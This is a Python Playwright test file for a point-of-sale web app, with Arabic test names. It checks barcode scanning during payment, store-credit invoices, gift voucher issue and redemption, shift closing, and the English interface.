@test('v373: مسح الباركود ونافذة الدفع أو العميل مفتوحة ما بيغيّر ولا بيحفظ، والكبس بالإيد شغّال')
def t_scan_in_pay(pg):
    _pos(pg)
    st = "()=>[Object.keys(D.invs).length,V.psel,V.cart.length,Object.keys(D.clients).length]"
    pg.evaluate("()=>{A.add({id:'a'});A.save()}"); pg.wait_for_timeout(200)
    pg.keyboard.press('2'); pg.wait_for_timeout(150)
    _scan(pg, '100233')
    assert 'طريقة الدفع' in pg.evaluate(WIN) and pg.evaluate(st) == [0, 'visa', 1, 0], pg.evaluate(st)
    _scan(pg, 'D0031')
    assert 'طريقة الدفع' in pg.evaluate(WIN) and pg.evaluate(st) == [0, 'visa', 1, 0], pg.evaluate(st)
    pg.wait_for_timeout(150); pg.keyboard.press('3'); pg.keyboard.press('Enter'); pg.wait_for_timeout(200)
    assert 'بيانات العميل' in pg.evaluate(WIN), pg.evaluate(WIN)
    pg.keyboard.type('079', delay=90); pg.wait_for_timeout(150)
    _scan(pg, '100233')
    assert 'بيانات العميل' in pg.evaluate(WIN) and pg.evaluate("document.querySelector('#cph').value") == '079', pg.evaluate(WIN)
    assert pg.evaluate(st) == [0, 'click', 1, 0], pg.evaluate(st)
    pg.keyboard.type('1234567', delay=90); pg.wait_for_timeout(100); pg.keyboard.press('Enter'); pg.wait_for_timeout(300)
    r = pg.evaluate("()=>Object.values(D.invs).map(i=>[i.pay.click,i.cp])")
    assert r == [[15, '0791234567']], r

@test('v373: كل كبسة Enter لنافذة وحدة (تأكيد إغلاق الصندوق، وبيانات العميل بعد الدفع المقسّم)')
def t_enter_once(pg):
    _pos(pg)
    pg.evaluate("()=>{A.add({id:'a'});A.save()}"); pg.wait_for_timeout(200)
    pg.keyboard.press('4'); pg.keyboard.press('Enter'); pg.wait_for_timeout(200)
    pg.fill('#sc', '10'); pg.fill('#sv', '5'); pg.press('#sv', 'Enter'); pg.wait_for_timeout(300)
    assert 'بيانات العميل' in pg.evaluate(WIN) and pg.evaluate("Object.keys(D.invs).length") == 0, pg.evaluate(WIN)
    pg.click('#sk'); pg.wait_for_timeout(300)
    assert pg.evaluate("Object.values(D.invs).map(i=>[i.pay.cash,i.pay.visa])") == [[10, 5]]
    assert pg.evaluate("document.querySelector('#m').onkeydown") is None
    pg.evaluate("A.close()"); pg.wait_for_timeout(200)
    pg.fill('#cnt', '0'); pg.press('#cnt', 'Enter'); pg.wait_for_timeout(300)
    assert 'تأكيد إغلاق الصندوق' in pg.evaluate(WIN) and pg.evaluate("!!curShift()"), pg.evaluate(WIN)
    _scan(pg, '100233')
    assert 'تأكيد إغلاق الصندوق' in pg.evaluate(WIN) and pg.evaluate("!!curShift()"), 'scan confirmed'
    pg.keyboard.press('Enter'); pg.wait_for_timeout(300)
    assert not pg.evaluate("!!curShift()")

@test('v373: نافذة فتح الصندوق الإجباري بتكتب العملة')
def t_open_cur(pg):
    _pos(pg)
    pg.evaluate("A.openForce()"); t = pg.evaluate(WIN)
    assert 'المبلغ الافتتاحي (JD)' in t and '$' not in t, t
    pg.press('#foa', 'Enter'); pg.wait_for_timeout(200)
    assert pg.evaluate("Object.keys(D.shifts).length") == 2


@test('فاتورة رصيد (v374): المواد بترجع للمخزون والكاش ما بينقص، بتنطبع باسم الزبون ورقمه، والبحث بالاسم أو الهاتف بيطلّع الرصيد، والصرف بيخصم منه والباقي كاش')
def t_store_credit(pg):
    r = pg.evaluate(r"""()=>{V.li=true;const o={},pr=[];window.print=()=>pr.push(document.getElementById('rc').textContent);const q=s=>document.querySelector(s),
      set=(s,v)=>{const x=q(s);x.value=v;x.dispatchEvent(new Event('input',{bubbles:true}))};
      V.pe=null;A.add({id:'a'});A.commit({cash:15});o.cash0=boxExp('s1',0,shiftTot('s1').cash);
      A.crnew();o.hd=q('.ph2 h3').textContent.includes('فاتورة رصيد');A.add({id:'a'});A.save();
      q('#ok').click();o.need=q('#m').style.display;set('#m [data-k=cp]','٠٧٩١٢٣٤٥٦٧');set('#m [data-k=cn]','سامر علي');q('#ok').click();
      const [id,i]=Object.entries(D.invs).find(x=>x[1].vc);o.inv=[i.ret,i.total,i.pay.vch,i.pay.cash,i.cp,i.cn,/^7\d{7}$/.test(i.vc)];o.qty=D.items.a.qty;o.cash1=boxExp('s1',0,shiftTot('s1').cash);
      o.print=[pr.length,pr[0].includes('STORE CREDIT'),pr[0].includes('سامر علي'),pr[0].includes('0791234567'),pr[0].includes(i.vc)];o.flags=[V.ret,V.cr];
      A.tab({id:'crd'});o.all=document.querySelectorAll('.vrw').length;set('#vq','سامر');o.byName=q('.vrw .vam b').textContent.replace(/[^\d.]/g,'');set('#vq','1234567');o.byPhone=document.querySelectorAll('.vrw').length;set('#vq','خالد');o.none=document.querySelectorAll('.vrw').length;V.vq='';
      /* الصرف: فاتورة 20 = 15 رصيد + 5 كاش */
      A.tab({id:'pos'});A.add({id:'a'});V.cart[0].p=20;A.save();const n=document.querySelectorAll('#m [data-pt]').length;q('#m [data-pt=vch]').click();q('#pok').click();
      set('#vpq','0791234567');q('.vpi').click();o.opts=[n,q('#vps').textContent.replace(/[^\d. ]/g,' ').trim().split(/ +/).join()];q('#ok').click();
      const s=Object.values(D.invs).find(x=>x.vu);o.sale=[s.total,s.pay.vch,s.pay.cash,s.cp,vGet(id).bal,canEd(s),canEd(i)];o.cash2=boxExp('s1',0,shiftTot('s1').cash);
      o.tot=closeSum('s1',{}).total;printInv(s);o.left=pr.pop().includes('Remaining credit');
      /* إلغاء فاتورة رصيد مستخدمة ممنوع، وإلغاء البيع بيرجّع الرصيد */
      let asked=0;const cd=window.cdel;window.cdel=(t,cb)=>{asked++;cb()};voidInv(id);o.blk=[asked,!!D.invs[id].void];voidInv(Object.keys(D.invs).find(k=>D.invs[k]===s));o.back=vGet(id).bal;window.cdel=cd;
      V.ret=true;V.cr=false;A.add({id:'a'});A.save();o.retOpts=document.querySelectorAll('#m [data-pt]').length;q('#no').click();return o}""")
    assert r['cash0'] == r['cash1'] == 15 and r['cash2'] == 20, r
    assert r['hd'] and r['need'] == 'flex' and r['inv'] == [True, 15, 15, 0, '0791234567', 'سامر علي', True] and r['qty'] == 10, r
    assert r['print'] == [1, True, True, True, True] and r['flags'] == [False, False], r
    assert r['all'] == 1 and r['byName'] == '15.000' and r['byPhone'] == 1 and r['none'] == 0, r
    assert r['opts'] == [5, '15.000,5.000'] and r['sale'] == [20, 15, 5, '0791234567', 0, False, False], r
    assert r['tot'] == 20 and r['left'] and r['blk'] == [0, False] and r['back'] == 15 and r['retOpts'] == 3, r

@test('Gift Voucher (v374): الإصدار بيطبع القسيمة وبيدخل الكاش على الصندوق بدون ما ينحسب مبيعات، والصرف بمسح الباركود، والمنتهية ما بتنصرف، والإلغاء بيرجّع المبلغ')
def t_gift_voucher(pg):
    a = pg.evaluate(r"""()=>{V.li=true;window.__pr=[];window.print=()=>__pr.push(document.getElementById('rc').textContent);const q=s=>document.querySelector(s),o={};render(true);
      o.rail=[...document.querySelectorAll('#snv .snv-ri[data-id]')].map(b=>b.dataset.id).filter(k=>k=='gv'||k=='crd').join();q('#snv .snv-i[data-id=gv]').click();o.tab=V.tab;
      const go=(x)=>{q('[data-a=vnew]').click();for(const k in x)q('#m [data-k='+k+']').value=x[k];q('#ok').click()};
      go({amt:'0',cn:'ليلى',cp:'0790000001'});o.bad=[q('#m').style.display,Object.keys(D.vch).length];q('#no').click();
      go({amt:'30',cn:'ليلى <b>',cp:'0790000001',from:'رامي'});go({amt:'10',cn:'نور',cp:'0790000002'});const L=Object.entries(D.vch),[id,v]=L.find(x=>x[1].amt==30),ex=L.find(x=>x[1].amt==10)[0];
      o.v=[v.pay,v.sh,v.from,v.cn];o.pr=[__pr.length,__pr[0].includes('GIFT VOUCHER'),__pr[0].includes('ليلى <b>'),__pr[0].includes('30.000'),__pr[0].includes(v.code)];
      const t=Date.now();o.acc=[accCalc(t-1e6,t+1e6).gross,accCalc(t-1e6,t+1e6).gv.cash,shiftTot('s1').cash,boxExp('s1',5,0),vDue()];
      put('vch',ex,{...D.vch[ex],exp:'2020-01-01'});o.due=vDue();A.tab({id:'pos'});A.add({id:'a'});window.__c=v.code;window.__id=id;window.__ex=ex;return o}""")
    assert a['rail'] == 'gv,crd' and a['tab'] == 'gv' and a['bad'] == ['flex', 0], a
    assert a['v'] == ['cash', 's1', 'رامي', 'ليلى <b>'] and a['pr'] == [2, True, True, True, True], a
    assert a['acc'] == [0, 40, 0, 45, 40] and a['due'] == 30, a
    pg.wait_for_timeout(200); pg.evaluate('()=>A.save()'); pg.keyboard.press('5'); pg.keyboard.press('Enter'); pg.wait_for_timeout(200)
    # مسحة باركود القسيمة: بتختارها وما بتأكد الدفع لحالها
    pg.keyboard.type(pg.evaluate('()=>__c'), delay=5); pg.keyboard.press('Enter'); pg.wait_for_timeout(150)
    b = pg.evaluate(r"""()=>{const q=s=>document.querySelector(s),o={};o.sel=[document.querySelectorAll('.vpi.on').length,q('#m').style.display,Object.values(D.invs).length];q('#ok').click();
      if(q('#sk'))q('#sk').click();const s=Object.values(D.invs).find(x=>x.vu);o.s=[s.total,s.pay.vch,s.pay.cash,vGet(__id).bal,vGet(__id).used];
      const ok=()=>q('#ok').click();A.tab({id:'gv'});V.vq='ليلى';render(true);o.del=!!q('[data-a=vdel]');V.vq='';const mt=window.mgrThen;window.mgrThen=(t,c)=>c();A.vdel({id:__ex});ok();window.mgrThen=mt;
      o.ex=[!!D.vch[__ex].void,boxExp('s1',5,0)];window.printClosing=()=>{};window.backupClose=()=>{};window.cloudBackup=()=>{};V.cnt=35;A.doclose();const c=D.shifts.s1;o.cl=[c.exp,c.gv.cash,c.sum.total,c.sum.cash];
      const h=closeHtml(c,'s1').replace(/<[^>]+>/g,' ');o.h=[/Gift vouchers - Cash\s+30\.000/.test(h),/Store credit \/ voucher\s+15\.000/.test(h),/Expected cash\s+30\.000/.test(h)];return o}""")
    assert b['sel'] == [1, 'flex', 0] and b['s'] == [15, 15, 0, 15, 15], b
    assert b['del'] is False and b['ex'] == [True, 35] and b['cl'] == [30, 30, 15, 0] and b['h'] == [True, True, True], b

@test('الإنجليزي: شاشتين Gift Voucher والرصيد ونوافذهم بدون نص عربي (v374)')
def t_en_voucher(pg):
    r = pg.evaluate(r"""async()=>{V.li=true;const w=n=>new Promise(r=>setTimeout(r,n)),AR=/[؀-ۿ]/,bad=[],chk=(n,s)=>{const x=document.querySelector(s);const t=x.innerText+[...x.querySelectorAll('[placeholder]')].map(i=>i.placeholder).join(' ');const m=t.split('\n').filter(l=>AR.test(l));if(m.length)bad.push(n+': '+m.join('|'))};
      window.print=()=>{};put('vch','g1',{code:'70000001',amt:30,cn:'Sam',cp:'0790000001',pay:'cash',ts:Date.now(),sh:'s1',exp:'2099-01-01'});put('invs','c1',{no:1,rs:1,ret:true,ts:Date.now(),sh:'s1',lines:[{id:'a',n:'Shirt',q:1,p:15}],total:15,pay:{vch:15},vc:'70000002',cn:'Sam',cp:'0790000001'});
      put('invs','c2',{no:5,ts:Date.now(),sh:'s1',lines:[{id:'a',n:'Shirt',q:1,p:5}],total:5,pay:{vch:5},vu:[{v:'c1',a:5}]});
      saveUI({lang:'en'});I18N.sync('en');for(const k of ['gv','crd']){A.tab({id:k});await w(80);chk(k,'#main')}A.vnew();await w(80);chk('vnew','#m');document.querySelector('#no').click();
      vPick(20,()=>{});const q=document.querySelector('#vpq');q.value='079';q.oninput();document.querySelector('.vpi').click();await w(80);chk('vPick','#m');document.querySelector('#no').click();vCust(5,()=>{});await w(80);chk('vCust','#m');document.querySelector('#no').click();
      saveUI({lang:'ar'});I18N.sync('ar');return bad}""")
    assert r == [], r

def main():
    res = []
    with sync_playwright() as p:
        b = p.chromium.launch()
        for name, fn in TESTS.items():
            ctx = b.new_context(); pg = ctx.new_page(); errs = []
            pg.on('pageerror', lambda e: errs.append(str(e)))
            pg.route('**/*', lambda r: r.abort() if not r.request.url.startswith('file:') else r.continue_())
            try:
                pg.goto(URL); pg.wait_for_timeout(2500); pg.evaluate(SETUP)
                fn(pg)
                if errs: raise AssertionError('page errors: ' + '; '.join(errs[:2]))
                res.append((name, 'PASS', ''))
            except Exception as e:
                res.append((name, 'FAIL', str(e)[:300]))
            ctx.close()
        b.close()
    for n, s, m in res: print(f'{s:4}  {n}  {m}')
    fails = sum(1 for r in res if r[1] == 'FAIL')
    print(f'\n{len(res)-fails}/{len(res)} PASS')
    sys.exit(1 if fails else 0)

if __name__ == '__main__':
    main()
